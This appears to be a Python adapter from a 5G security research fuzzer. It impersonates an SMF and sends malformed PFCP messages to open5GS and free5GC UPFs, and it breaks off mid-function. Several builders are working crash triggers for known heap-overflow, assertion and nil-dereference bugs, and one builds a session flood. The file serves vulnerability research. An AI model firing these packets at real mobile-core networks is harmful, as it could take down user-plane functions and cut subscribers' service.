#!/usr/bin/env python3
"""
PFCP/N4 Protocol Adapter for RL fuzzing of open5GS and free5GC UPF.

PFCP (Packet Forwarding Control Protocol, 3GPP TS 29.244) runs over UDP
port 8805.  The SMF is the PFCP Control Plane (CP) function; the UPF is the
User Plane (UP) function.  This adapter impersonates the SMF to send
malformed PFCP messages directly to the UPF — no handshake, no auth.

Architecture per target
-----------------------
open5GS:  separate amf/smf/upf processes → UPF binds 0.0.0.0:8805 UDP.
          C parser in lib/pfcp/ogs-pfcp.c; crashes found: heap overflow in
          ogs_pfcp_extract_node_id() (#2893), ogs_pkbuf_pull assertion (#2895),
          and stack buffer overflow in Node ID value copy.

free5GC:  separate smf/upf binaries (go-upf) → UPF binds :8805 UDP.
          Go parser; crashes found: nil deref in
          HandlePfcpAssociationSetupRequest when Node ID IE absent (#1742),
          panic in session handler on empty FAR.

Usage
-----
    python -m fuzzer.rl.train_protocol --protocol pfcp \\
        --target-host 127.0.0.10 --target-port 8805   \\
        --persistent-conn --timesteps 50000 --max-steps 30

Wire format (3GPP TS 29.244 §7.2.2)
-------------------------------------
Node message (S=0, no SEID):
  [0x20][msg_type][len_hi][len_lo][seq_b2][seq_b1][seq_b0][spare=0x00][IEs...]

Session message (S=1, SEID present):
  [0x21][msg_type][len_hi][len_lo][seid_8B][seq_b2][seq_b1][seq_b0][spare=0x00][IEs...]

IE:
  [type_hi][type_lo][len_hi][len_lo][value...]
"""

import glob
import ipaddress
import logging
import os
import random
import socket
import struct
import time
from typing import Any, Dict, List, Optional, Tuple

from fuzzer.rl.monitor import NfMonitor

from fuzzer.rl.base.protocol_adapter import (
    FieldDefinition,
    FuzzScenario,
    HealthCheckResult,
    PayloadTarget,
    ProtocolAdapter,
    StateTransition,
    register_protocol,
)

logger = logging.getLogger(__name__)

# ── PFCP header constants ────────────────────────────────────────────────────
_HDR_NODE    = 0x20   # Version=1, FO=0, MP=0, S=0 (node messages, no SEID)
_HDR_SESSION = 0x21   # Version=1, S=1 (session messages, SEID present) — S is bit 1 per TS 29.244 §7.2.2

# ── PFCP message types (3GPP TS 29.244 Table 7.2.2-1) ───────────────────────
_MSG_HEARTBEAT_REQ  = 1
_MSG_HEARTBEAT_RESP = 2
_MSG_ASSOC_SETUP_REQ  = 5
_MSG_ASSOC_SETUP_RESP = 6
_MSG_ASSOC_UPDATE_REQ = 7
_MSG_ASSOC_RELEASE_REQ = 9
_MSG_NODE_REPORT_REQ   = 12
_MSG_SESSION_ESTAB_REQ  = 50
_MSG_SESSION_ESTAB_RESP = 51
_MSG_SESSION_MOD_REQ    = 52
_MSG_SESSION_DEL_REQ    = 54

# ── PFCP IE types (from open5GS ogs-pfcp.h + 3GPP TS 29.244 Table 7.5.2-1) ──
_IE_CREATE_PDR         = 1
_IE_PDI                = 2
_IE_CREATE_FAR         = 3
_IE_FORWARDING_PARAMS  = 4
_IE_CREATE_QER         = 5
_IE_CAUSE              = 19
_IE_SOURCE_INTERFACE   = 20
_IE_F_TEID             = 21
_IE_NETWORK_INSTANCE   = 22
_IE_PRECEDENCE         = 29
_IE_APPLY_ACTION       = 44
_IE_PDR_ID             = 56
_IE_F_SEID             = 57
_IE_NODE_ID            = 60
_IE_RECOVERY_TS        = 96
_IE_FAR_ID             = 108

# ── Additional PFCP IEs for guided PFCP fuzzing ─────────────────────────────
_IE_SDF_FILTER              = 23
_IE_OUTER_HEADER_CREATION   = 84


# ── Source/Destination Interface values ─────────────────────────────────────
_IFACE_ACCESS = 0
_IFACE_CORE   = 1
_IFACE_SGI    = 2

# ── Default fuzzer identity ──────────────────────────────────────────────────
_FUZZ_SMF_IP  = '127.0.0.1'   # overridden at runtime via check_health()
_FUZZ_SMF_SEID = 0xF0000001


# ── Binary helpers ───────────────────────────────────────────────────────────

def _ie(ie_type: int, value: bytes) -> bytes:
    """Encode a PFCP IE: 2-byte type + 2-byte length + value."""
    return struct.pack('>HH', ie_type, min(len(value), 0xFFFF)) + value


def _ie_declared(ie_type: int, declared_len: int, value: bytes) -> bytes:
    """Encode an IE while controlling the declared length explicitly.

    This is useful for grammar-aware fuzzing of TLV length fields. The value
    bytes are still appended as provided, so declared_len may be shorter, equal
    to, or longer than the actual value length.
    """
    return struct.pack('>HH', ie_type, declared_len & 0xFFFF) + value


def _ie_node_id(ip: str) -> bytes:
    """Node ID IE (type 60): type-byte=0x00 for IPv4 + 4-byte address."""
    return _ie(_IE_NODE_ID, b'\x00' + ipaddress.IPv4Address(ip).packed)


def _ie_node_id_overflow(extra: int = 200) -> bytes:
    """Node ID IE with declared length larger than actual value.

    Triggers ogs_pfcp_extract_node_id() heap/stack overflow in open5GS
    (issue #2893): the parser trusts the IE length and copies it into a
    fixed-size buffer.
    """
    real_val = b'\x00' + ipaddress.IPv4Address('127.0.0.1').packed  # 5 bytes
    # Clamp to 16-bit max (IE length field is 2 bytes per 3GPP TS 29.244 §7.1)
    overflow_len = min(len(real_val) + extra, 0xFFFF)
    return struct.pack('>HH', _IE_NODE_ID, overflow_len) + real_val


def _ie_node_id_truncated() -> bytes:
    """Node ID IE with declared length 5 but only 2 value bytes (truncated)."""
    return struct.pack('>HH', _IE_NODE_ID, 5) + b'\x00\x7f'


# Seconds between the NTP epoch (1900-01-01) and the Unix epoch (1970-01-01).
_NTP_UNIX_OFFSET = 2208988800

# PFCP Recovery Time Stamp = the instant this fuzzer (acting as SMF) STARTED,
# per TS 23.007 — NOT the instant a message is sent. It MUST stay constant for
# the life of the process: the UPF stores the peer's recovery timestamp and
# reads ANY increase as "peer restarted", tearing down the association and its
# sessions. Frozen once here, shared by every builder, so normal traffic never
# looks like a restart.
_PFCP_RECOVERY_NTP = (int(time.time()) + _NTP_UNIX_OFFSET) & 0xFFFFFFFF


def _recovery_ts_value(offset: int = 0) -> int:
    return (_PFCP_RECOVERY_NTP + offset) & 0xFFFFFFFF


def _ie_recovery_ts(offset: int = 0) -> bytes:
    """Recovery Time Stamp IE (type 96): 4-byte NTP timestamp, frozen at start."""
    return _ie(_IE_RECOVERY_TS, struct.pack('>I', _recovery_ts_value(offset)))


def _ie_f_seid(seid: int, ip: str) -> bytes:
    """F-SEID IE (type 57): flags(1) + SEID(8) + IPv4(4).
    flags=0x02 → V4=1, V6=0.
    """
    return _ie(_IE_F_SEID,
               struct.pack('>BQ', 0x02, seid) + ipaddress.IPv4Address(ip).packed)


def _ie_pdr_id(pdr_id: int) -> bytes:
    return _ie(_IE_PDR_ID, struct.pack('>H', pdr_id))


def _ie_far_id(far_id: int) -> bytes:
    return _ie(_IE_FAR_ID, struct.pack('>I', far_id))


def _ie_precedence(prec: int = 100) -> bytes:
    return _ie(_IE_PRECEDENCE, struct.pack('>I', prec))


def _ie_source_iface(iface: int = _IFACE_ACCESS) -> bytes:
    return _ie(_IE_SOURCE_INTERFACE, bytes([iface & 0x0F]))


# Apply Action flags — open5GS encodes this IE as a 2-octet UINT16
# (ogs_pfcp_tlv_desc_apply_action = OGS_TLV_UINT16, length 2). The flags sit in
# the high octet, so DROP=(1<<8), FORW=(1<<9)... (TS 29.244 §8.2.26 octet 5).
_PFCP_APPLY_ACTION_DROP = 0x0100
_PFCP_APPLY_ACTION_FORW = 0x0200
_PFCP_APPLY_ACTION_BUFF = 0x0400
_PFCP_APPLY_ACTION_NOCP = 0x0800


def _ie_apply_action(action: int = _PFCP_APPLY_ACTION_FORW) -> bytes:
    """Apply Action IE as a 2-octet UINT16 (open5GS-compatible).
    DROP=0x0100, FORW=0x0200, BUFF=0x0400, NOCP=0x0800."""
    return _ie(_IE_APPLY_ACTION, struct.pack('>H', action & 0xFFFF))


def _ie_cause(cause: int = 1) -> bytes:
    """Cause IE. 1=Request accepted."""
    return _ie(_IE_CAUSE, bytes([cause]))


def _grouped_ie(ie_type: int, *children: bytes) -> bytes:
    """Build a grouped IE containing concatenated child IEs."""
    body = b''.join(children)
    return _ie(ie_type, body)


def _pdi_ie(source_iface: int = _IFACE_ACCESS) -> bytes:
    return _grouped_ie(_IE_PDI, _ie_source_iface(source_iface))


def _create_pdr(pdr_id: int, far_id: int,
                source_iface: int = _IFACE_ACCESS) -> bytes:
    return _grouped_ie(
        _IE_CREATE_PDR,
        _ie_pdr_id(pdr_id),
        _ie_precedence(100),
        _pdi_ie(source_iface),
        _ie_far_id(far_id),
    )


def _create_far(far_id: int, action: int = _PFCP_APPLY_ACTION_FORW) -> bytes:
    return _grouped_ie(
        _IE_CREATE_FAR,
        _ie_far_id(far_id),
        _ie_apply_action(action),
    )


# ── Guided PFCP IE helpers ─────────────────────────────────────────────────

def _ie_recovery_ts_with_length(declared_len: int = 4) -> bytes:
    """Recovery Time Stamp with a fuzzed declared length (#4568 family).

    The VALUE is the SAME frozen process-start NTP timestamp as every other
    builder (correct era), so fuzzing the *length* never shifts the timestamp
    and never makes the UPF see a restart as a side effect. Only the declared
    length is fuzzed here.
    """
    raw = struct.pack('>I', _recovery_ts_value())
    actual = raw[:max(0, min(declared_len, len(raw)))]
    return _ie_declared(_IE_RECOVERY_TS, declared_len, actual)


def _ie_outer_header_creation(description: int = 0x0100,
                              declared_len: int = 8) -> bytes:
    """Outer Header Creation with fuzzed length/description.

    Length 0 is the known #4423 calibration value. Other lengths let the RL
    agent explore the same sensitive IE without being forced to replay the PoC.
    """
    if declared_len <= 0:
        value = b''
    elif declared_len == 1:
        value = struct.pack('>H', description & 0xFFFF)[:1]
    else:
        # Description(2) + optional TEID(4) + optional IPv4(4). Truncate/pad to
        # the requested declared length so most actions remain self-consistent.
        base = (struct.pack('>H', description & 0xFFFF)
                + struct.pack('>I', 0x01020304)
                + ipaddress.IPv4Address('127.0.0.7').packed)
        actual_len = max(0, min(declared_len, len(base)))
        value = base[:actual_len]
    return _ie_declared(_IE_OUTER_HEADER_CREATION, declared_len, value)


def _ie_sdf_filter(flow_variant: str = 'valid',
                   declared_flow_len: Optional[int] = None) -> bytes:
    """SDF Filter with fuzzed flow-description content and internal length.

    Format: flags(1) + spare2(1) + flow_description_len(2) + flow_description.
    The FD flag is set so Open5GS reaches the SDF flow-description parser.
    """
    variants = {
        'valid': b'permit out ip from any to assigned',
        'empty': b'',
        'spaces': b'   ',
        'nul': b'\x00',
        'short': b'p',
        'invalid_keyword': b'garbage',
        'long_tokens': b'permit out ip from any to assigned ' + b' '.join([b'tok'] * 80),
        'oversized': b'permit out ip from any to assigned ' + b'A' * 2048,
    }
    desc = variants.get(str(flow_variant), variants['valid'])
    if declared_flow_len is None:
        declared_flow_len = len(desc)
    value = b'\x01' + b'\x00' + struct.pack('>H', declared_flow_len & 0xFFFF) + desc
    return _ie(_IE_SDF_FILTER, value)


def _pdi_ie_with_sdf_filter(flow_variant: str = 'valid',
                            declared_flow_len: Optional[int] = None,
                            source_iface: int = _IFACE_ACCESS) -> bytes:
    return _grouped_ie(
        _IE_PDI,
        _ie_source_iface(source_iface),
        _ie_sdf_filter(flow_variant, declared_flow_len),
    )


def _create_pdr_with_sdf_filter(pdr_id: int, far_id: int,
                                flow_variant: str = 'valid',
                                declared_flow_len: Optional[int] = None) -> bytes:
    return _grouped_ie(
        _IE_CREATE_PDR,
        _ie_pdr_id(pdr_id),
        _ie_precedence(100),
        _pdi_ie_with_sdf_filter(flow_variant, declared_flow_len),
        _ie_far_id(far_id),
    )


def _create_far_with_outer_header_creation(far_id: int = 1,
                                           action: int = _PFCP_APPLY_ACTION_FORW,
                                           ohc_description: int = 0x0100,
                                           ohc_length: int = 8) -> bytes:
    return _grouped_ie(
        _IE_CREATE_FAR,
        _ie_far_id(far_id),
        _ie_apply_action(action),
        _grouped_ie(
            _IE_FORWARDING_PARAMS,
            _ie_outer_header_creation(ohc_description, ohc_length),
        ),
    )


def _create_pdr_far_consistency(mode: str = 'valid',
                                action: int = _PFCP_APPLY_ACTION_FORW) -> Tuple[bytes, bytes]:
    """Build PDR/FAR combinations for consistency fuzzing."""
    if mode == 'missing_far':
        return _create_pdr(1, 1), b''
    if mode == 'far_id_mismatch':
        return _create_pdr(1, 99), _create_far(1, action)
    if mode == 'zero_ids':
        return _create_pdr(0, 0), _create_far(0, action)
    if mode == 'max_ids':
        return _create_pdr(0xFFFF, 0xFFFFFFFF), _create_far(0xFFFFFFFF, action)
    if mode == 'duplicate_pdr':
        pdr = _create_pdr(1, 1) + _create_pdr(1, 1)
        return pdr, _create_far(1, action)
    if mode == 'duplicate_far':
        return _create_pdr(1, 1), _create_far(1, action) + _create_far(1, action)
    return _create_pdr(1, 1), _create_far(1, action)


# ── Header builders ──────────────────────────────────────────────────────────

def _node_hdr(msg_type: int, body: bytes, seq: int = 1) -> bytes:
    """Build a node-message PFCP header (no SEID)."""
    length = len(body) + 4   # body + seq(3) + spare(1)
    return (struct.pack('>BBH', _HDR_NODE, msg_type, length)
            + struct.pack('>BBB', (seq >> 16) & 0xFF, (seq >> 8) & 0xFF, seq & 0xFF)
            + b'\x00'
            + body)


def _session_hdr(msg_type: int, seid: int, body: bytes, seq: int = 1) -> bytes:
    """Build a session-message PFCP header (with SEID)."""
    length = len(body) + 12  # body + seid(8) + seq(3) + spare(1)
    return (struct.pack('>BBH', _HDR_SESSION, msg_type, length)
            + struct.pack('>Q', seid)
            + struct.pack('>BBB', (seq >> 16) & 0xFF, (seq >> 8) & 0xFF, seq & 0xFF)
            + b'\x00'
            + body)


# ── Complete message builders ────────────────────────────────────────────────

def _heartbeat_req(seq: int = 1) -> bytes:
    body = _ie_recovery_ts()
    return _node_hdr(_MSG_HEARTBEAT_REQ, body, seq)


def _assoc_setup_req(smf_ip: str, seq: int = 1) -> bytes:
    body = _ie_node_id(smf_ip) + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_no_node_id(seq: int = 1) -> bytes:
    """Association Setup without mandatory Node ID — free5GC nil deref."""
    body = _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_no_recovery_ts(smf_ip: str, seq: int = 1) -> bytes:
    """Association Setup without mandatory Recovery Time Stamp."""
    body = _ie_node_id(smf_ip)
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_overflow_node_id(extra: int = 200, seq: int = 1) -> bytes:
    """Association Setup with oversized Node ID — open5GS heap overflow."""
    body = _ie_node_id_overflow(extra) + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_truncated_node_id(seq: int = 1) -> bytes:
    """Association Setup with truncated Node ID IE value."""
    body = _ie_node_id_truncated() + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_wrong_version(smf_ip: str, seq: int = 1) -> bytes:
    """Association Setup with version byte = 0 (invalid, must be 1)."""
    msg = _assoc_setup_req(smf_ip, seq)
    return b'\x00' + msg[1:]


def _assoc_update_req(smf_ip: str, seq: int = 2) -> bytes:
    body = _ie_node_id(smf_ip) + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_UPDATE_REQ, body, seq)


def _assoc_release_req(smf_ip: str, seq: int = 3) -> bytes:
    body = _ie_node_id(smf_ip)
    return _node_hdr(_MSG_ASSOC_RELEASE_REQ, body, seq)


def _session_estab_req(smf_ip: str, local_seid: int, seq: int = 1,
                       action: int = _PFCP_APPLY_ACTION_FORW) -> bytes:
    """Minimal valid PFCP Session Establishment Request.
    SEID=0 in the header (new session; UPF assigns the C-SEID).
    'action' feeds the Create FAR Apply Action, so far_action fuzzing is effective.
    """
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr(pdr_id=1, far_id=1, source_iface=_IFACE_ACCESS)
        + _create_far(far_id=1, action=action)
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _session_estab_no_far(smf_ip: str, local_seid: int, seq: int = 1) -> bytes:
    """Session Establishment missing mandatory Create FAR — triggers error path."""
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr(pdr_id=1, far_id=1)
        # No Create FAR
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _session_estab_overflow_pdr(smf_ip: str, local_seid: int,
                                extra: int = 300, seq: int = 1) -> bytes:
    """Session Establishment with oversized PDR grouped IE.

    The declared length of the Create PDR IE exceeds the actual content.
    open5GS ogs_pkbuf_pull() asserts len <= remaining → assert failure (#2895).
    """
    real_pdr = _create_pdr(pdr_id=1, far_id=1)
    # Claim the PDR IE is 'extra' bytes longer than it actually is
    pdr_type, real_len = struct.unpack('>HH', real_pdr[:4])
    overflow_pdr = struct.pack('>HH', pdr_type, min(real_len + extra, 0xFFFF)) + real_pdr[4:]
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + overflow_pdr
        + _create_far(far_id=1)
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _session_estab_no_seid_flag(smf_ip: str, local_seid: int,
                                seq: int = 1) -> bytes:
    """Session Establishment sent as a node message (S=0, no SEID).
    UPF receives a session message without SEID — parser state mismatch.
    """
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr(pdr_id=1, far_id=1)
        + _create_far(far_id=1)
    )
    return _node_hdr(_MSG_SESSION_ESTAB_REQ, body, seq)


def _session_estab_max_seid(smf_ip: str, local_seid: int, seq: int = 1) -> bytes:
    """Session Establishment with SEID = 0xFFFFFFFFFFFFFFFF (max uint64)."""
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr(pdr_id=1, far_id=1)
        + _create_far(far_id=1)
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0xFFFFFFFFFFFFFFFF, body, seq)


def _session_mod_req(smf_ip: str, remote_seid: int, seq: int = 2) -> bytes:
    """Minimal PFCP Session Modification Request."""
    body = _ie_f_seid(_FUZZ_SMF_SEID, smf_ip)
    return _session_hdr(_MSG_SESSION_MOD_REQ, remote_seid, body, seq)


def _free5gc_session_mod_sdf_filter(remote_seid: int,
                                    declared_flow_len: int = 34,
                                    seq: int = 2) -> bytes:
    """free5GC #746 family: malformed SDF in a Session Modification.

    Add a *new* PDR/FAR pair (ID 2) so that a valid preceding establishment
    with PDR/FAR ID 1 does not make this a duplicate-rule request.  A one-byte
    Flow Description claims `declared_flow_len` bytes, exercising the bounds
    check in the SDF parser.  A REAL remote UPF SEID is necessary to reach
    the handler; the generic environment currently prebuilds whole sequences.
    """
    body = (_create_pdr_with_sdf_filter(2, 2, flow_variant='nul',
                                        declared_flow_len=declared_flow_len)
            + _create_far(2))
    return _session_hdr(_MSG_SESSION_MOD_REQ, remote_seid, body, seq)


def _session_mod_unknown_seid(smf_ip: str, seq: int = 2) -> bytes:
    """Session Modification with a SEID the UPF never issued."""
    body = _ie_f_seid(_FUZZ_SMF_SEID, smf_ip)
    return _session_hdr(_MSG_SESSION_MOD_REQ, 0xDEADBEEFDEADBEEF, body, seq)


def _session_del_req(remote_seid: int, seq: int = 3) -> bytes:
    """PFCP Session Deletion Request."""
    return _session_hdr(_MSG_SESSION_DEL_REQ, remote_seid, b'', seq)


def _session_del_unknown_seid(seq: int = 3) -> bytes:
    """Session Deletion with an unknown SEID."""
    return _session_hdr(_MSG_SESSION_DEL_REQ, 0xDEADBEEFDEADBEEF, b'', seq)


def _session_del_zero_seid(seq: int = 3) -> bytes:
    """Session Deletion with SEID=0 (invalid for deletion)."""
    return _session_hdr(_MSG_SESSION_DEL_REQ, 0, b'', seq)


def _session_del_fields(seid: int, seq: int = 3) -> bytes:
    """Session Deletion carrying the SEID straight from the fuzzed field.

    Unlike 'session_del' (which prefers the established _remote_seid), this
    builder puts the mutated SEID directly in the header, so the RL agent can
    actually explore invalid / out-of-domain SEIDs against a live session.
    """
    return _session_hdr(_MSG_SESSION_DEL_REQ, seid, b'', seq)


def _node_report_req(smf_ip: str, seq: int = 1) -> bytes:
    """Node Report Request — triggers node-level reporting handler."""
    body = _ie_node_id(smf_ip) + _ie_recovery_ts()
    return _node_hdr(_MSG_NODE_REPORT_REQ, body, seq)


def _empty_body_msg(msg_type: int, seq: int = 1) -> bytes:
    """Any message type with empty body."""
    return _node_hdr(msg_type, b'', seq)


def _unknown_msg_type(seq: int = 1) -> bytes:
    """Unknown/reserved message type (type=200)."""
    body = _ie_recovery_ts()
    return _node_hdr(200, body, seq)


def _truncated_header() -> bytes:
    """Only 3 bytes — truncated before length field."""
    return b'\x20\x05\x00'


def _zero_length_node_id(smf_ip: str, seq: int = 1) -> bytes:
    """Association Setup with Node ID IE declaring length=0."""
    bad_node_id = struct.pack('>HH', _IE_NODE_ID, 0)  # length=0
    body = bad_node_id + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _duplicate_node_id(smf_ip: str, seq: int = 1) -> bytes:
    """Association Setup with Node ID IE repeated twice."""
    body = _ie_node_id(smf_ip) + _ie_node_id(smf_ip) + _ie_recovery_ts()
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _assoc_setup_garbage_ie(smf_ip: str, seq: int = 1) -> bytes:
    """Association Setup followed by a garbage IE (type=0xFFFF, huge length)."""
    garbage = struct.pack('>HH', 0xFFFF, 0x1000) + b'\xAA' * 16
    body = _ie_node_id(smf_ip) + _ie_recovery_ts() + garbage
    return _node_hdr(_MSG_ASSOC_SETUP_REQ, body, seq)


def _session_estab_bad_cause(smf_ip: str, local_seid: int, seq: int = 1) -> bytes:
    """Session Establishment with a Cause IE (invalid for req — response-only)."""
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _ie_cause(0xFF)          # invalid cause value
        + _create_pdr(pdr_id=1, far_id=1)
        + _create_far(far_id=1)
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _heartbeat_short_integer_ie(ie_length: int = 1, seq: int = 1) -> bytes:
    """Guided #4568 family: Recovery Time Stamp IE with fuzzed length."""
    return _node_hdr(_MSG_HEARTBEAT_REQ, _ie_recovery_ts_with_length(ie_length), seq)


def _free5gc_heartbeat_sequence_overflow(extra_bytes: int = 3,
                                        seq: int = 1) -> bytes:
    """free5GC #496 family: malformed bytes at the 24-bit sequence boundary.

    PFCP sequence numbers are exactly 3 octets. Insert extra 0xff octets
    immediately after them, leaving the normal spare octet and IE afterward.
    Update the outer length to the real datagram size so only the *internal*
    header/IE interpretation is malformed.  This deliberately does NOT claim
    an ordinary PFCP sequence number can be larger than 24 bits.
    """
    n = max(1, min(int(extra_bytes), 8))
    raw = _heartbeat_req(seq)
    packet = raw[:7] + b'\xff' * n + raw[7:]
    return packet[:2] + struct.pack('>H', len(packet) - 4) + packet[4:]


def _session_estab_outer_header_creation_fields(smf_ip: str, local_seid: int,
                                                ohc_length: int = 8,
                                                ohc_description: int = 0x0100,
                                                action: int = _PFCP_APPLY_ACTION_FORW,
                                                seq: int = 1) -> bytes:
    """Guided OHC mutation: FAR/ForwardingParameters/OuterHeaderCreation fields."""
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr(pdr_id=1, far_id=1, source_iface=_IFACE_ACCESS)
        + _create_far_with_outer_header_creation(
            far_id=1,
            action=action,
            ohc_description=ohc_description,
            ohc_length=ohc_length,
        )
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _session_estab_ohc_zero_len(smf_ip: str, local_seid: int,
                                seq: int = 1) -> bytes:
    """Exact calibration for Open5GS #4423."""
    return _session_estab_outer_header_creation_fields(
        smf_ip, local_seid, ohc_length=0, ohc_description=0x0000,
        action=_PFCP_APPLY_ACTION_FORW, seq=seq)


def _session_estab_sdf_filter_fields(smf_ip: str, local_seid: int,
                                      flow_variant: str = 'valid',
                                      declared_flow_len: Optional[int] = None,
                                      action: int = _PFCP_APPLY_ACTION_FORW,
                                      seq: int = 1) -> bytes:
    """Guided SDF Filter mutation: flow-description content and length."""
    body = (
        _ie_node_id(smf_ip)
        + _ie_f_seid(local_seid, smf_ip)
        + _create_pdr_with_sdf_filter(
            pdr_id=1,
            far_id=1,
            flow_variant=flow_variant,
            declared_flow_len=declared_flow_len,
        )
        + _create_far(far_id=1, action=action)
    )
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _free5gc_session_estab_sdf_filter(smf_ip: str, local_seid: int,
                                      declared_flow_len: int = 34,
                                      seq: int = 1) -> bytes:
    """free5GC #1245: one-byte SDF data with a fuzzable declared length."""
    return _session_estab_sdf_filter_fields(
        smf_ip, local_seid, flow_variant='nul',
        declared_flow_len=declared_flow_len, seq=seq)


def _session_estab_pdr_far_consistency(smf_ip: str, local_seid: int,
                                        consistency_mode: str = 'valid',
                                        action: int = _PFCP_APPLY_ACTION_FORW,
                                        seq: int = 1) -> bytes:
    """Guided rule-consistency mutation: PDR/FAR IDs, missing FAR, duplicates."""
    pdr_part, far_part = _create_pdr_far_consistency(consistency_mode, action)
    body = _ie_node_id(smf_ip) + _ie_f_seid(local_seid, smf_ip) + pdr_part + far_part
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)


def _session_flood(smf_ip: str, local_seid: int, count: int = 10) -> List[bytes]:
    """Return 'count' Session Establishment Requests with distinct SEIDs."""
    msgs = []
    for i in range(count):
        msgs.append(_session_estab_req(smf_ip, local_seid + i, seq=i + 1))
    return msgs


# ── Observation constants ────────────────────────────────────────────────────

_RESP_TYPES = [
    'no_response', 'heartbeat_resp', 'assoc_setup_resp', 'assoc_update_resp',
    'assoc_release_resp', 'session_estab_resp', 'session_mod_resp',
    'session_del_resp', 'node_report_resp', 'error_resp', 'truncated',
    'unknown_resp', 'crash',
]

# New message builders are visible only when --core free5gc is selected.
_FREE5GC_CRASH_MSG_TYPES = (
    'free5gc_session_estab_sdf_filter',
    'free5gc_session_mod_sdf_filter',
    'free5gc_heartbeat_sequence_overflow',
)

_MSG_TYPES_LIST = [
    'heartbeat',
    'assoc_setup',
    'assoc_setup_no_node_id',
    'assoc_setup_no_recovery_ts',
    'assoc_setup_overflow_node_id',
    'assoc_setup_truncated_node_id',
    'assoc_setup_wrong_version',
    'assoc_setup_zero_length_node_id',
    'assoc_setup_duplicate_node_id',
    'assoc_setup_garbage_ie',
    'assoc_update',
    'assoc_release',
    'session_estab',
    'session_estab_no_far',
    'session_estab_overflow_pdr',
    'session_estab_no_seid_flag',
    'session_estab_max_seid',
    'session_estab_bad_cause',
    'heartbeat_short_integer_ie',
    'session_estab_outer_header_creation_fields',
    'session_estab_ohc_zero_len',
    'session_estab_sdf_filter_fields',
    'session_estab_pdr_far_consistency',
    'session_mod',
    'session_mod_unknown_seid',
    'session_del',
    'session_del_unknown_seid',
    'session_del_zero_seid',
    'session_del_fields',
    'node_report',
    'empty_body_assoc',
    'empty_body_session',
    'unknown_msg_type',
    'truncated_header',
]


@register_protocol('pfcp')
class PfcpAdapter(ProtocolAdapter):
    """PFCP/N4 fuzzer targeting open5GS UPF and free5GC go-upf on UDP 8805."""

    def __init__(self, smf_ip: str = '127.0.0.1', **kwargs):
        # Fake-SMF identity (Node ID / F-SEID CP address).  This is the fuzzer's
        # OWN address as a PFCP peer, NOT the UPF's.  When an explicit cp_ip is
        # given it is LOCKED: check_health must not overwrite it with target_host
        # (the UPF's N4 address), or the fuzzer announces the UPF's own address
        # as its Node ID/F-SEID — harmless on a 127.0.0.x localhost run, wrong on
        # a testbed with distinct N4 addresses.
        core = str(kwargs.get('core', 'open5gs')).lower()
        self._core = core
        cp_ip = kwargs.get('cp_ip')
        # This is our CP address, not the target UPF address.  It is also
        # where our UDP socket listens; never overwrite it in check_health().
        self._smf_ip = cp_ip or smf_ip
        self._cp_ip_locked: bool = cp_ip is not None
        # Open5GS sends Session Deletion Responses to the CP's PFCP well-known
        # port (8805).  free5GC's go-upf replies to the request source (8806).
        # Select automatically from --core (forwarded by train_protocol.py).
        self.LOCAL_PFCP_PORT = 8805 if core == 'open5gs' else 8806
        self._remote_seid: int = 0          # UPF-assigned SEID (from estab response)
        self._local_seid: int = _FUZZ_SMF_SEID
        self._seq: int = 1
        self._assoc_done: bool = False
        self._crash_this_step: bool = False   # set by compute_reward, read by the env
        self._warned_empty_log: bool = False

        # UPF process/log monitor — PFCP targets the UPF, so crash detection must
        # watch the UPF process + log, NOT UDP reachability (silence != crash).
        # NfMonitor only accepts protocol 'ngap'|'sbi'; we pass 'sbi' — depth
        # patterns won't be PFCP-specific but is_alive/detect_crash/anomaly_score
        # work regardless (they key off process liveness and log severity).
        runtime = kwargs.get('runtime', 'local')
        kubeconfig = kwargs.get('kubeconfig')
        k8s_namespace = kwargs.get('k8s_namespace')
        bin_dir = kwargs.get('bin_dir')
        go_cover_dir = kwargs.get('go_cover_dir')
        gcov_gcda_dir = kwargs.get('gcov_gcda_dir')
        gcov_src_dir = kwargs.get('gcov_src_dir')
        log_path = kwargs.get('nf_log')
        if not log_path and runtime != 'k8s':
            log_path = self._resolve_upf_log(core)
        self._monitor = NfMonitor(
            core=core,
            primary_nf='UPF',
            protocol='sbi',
            log_path=log_path,
            bin_dir=bin_dir,
            go_cover_dir=go_cover_dir,
            gcov_gcda_dir=gcov_gcda_dir,
            gcov_src_dir=gcov_src_dir,
            runtime=runtime,
            kubeconfig=kubeconfig,
            k8s_namespace=k8s_namespace,
        )

    @staticmethod
    def _resolve_upf_log(core: str) -> str:
        """Locate the UPF log: most recently modified /tmp/open5gs-*-logs/*upf*.log."""
        if core == 'open5gs':
            candidates = glob.glob('/tmp/open5gs-*-logs/*upf*.log')
            if candidates:
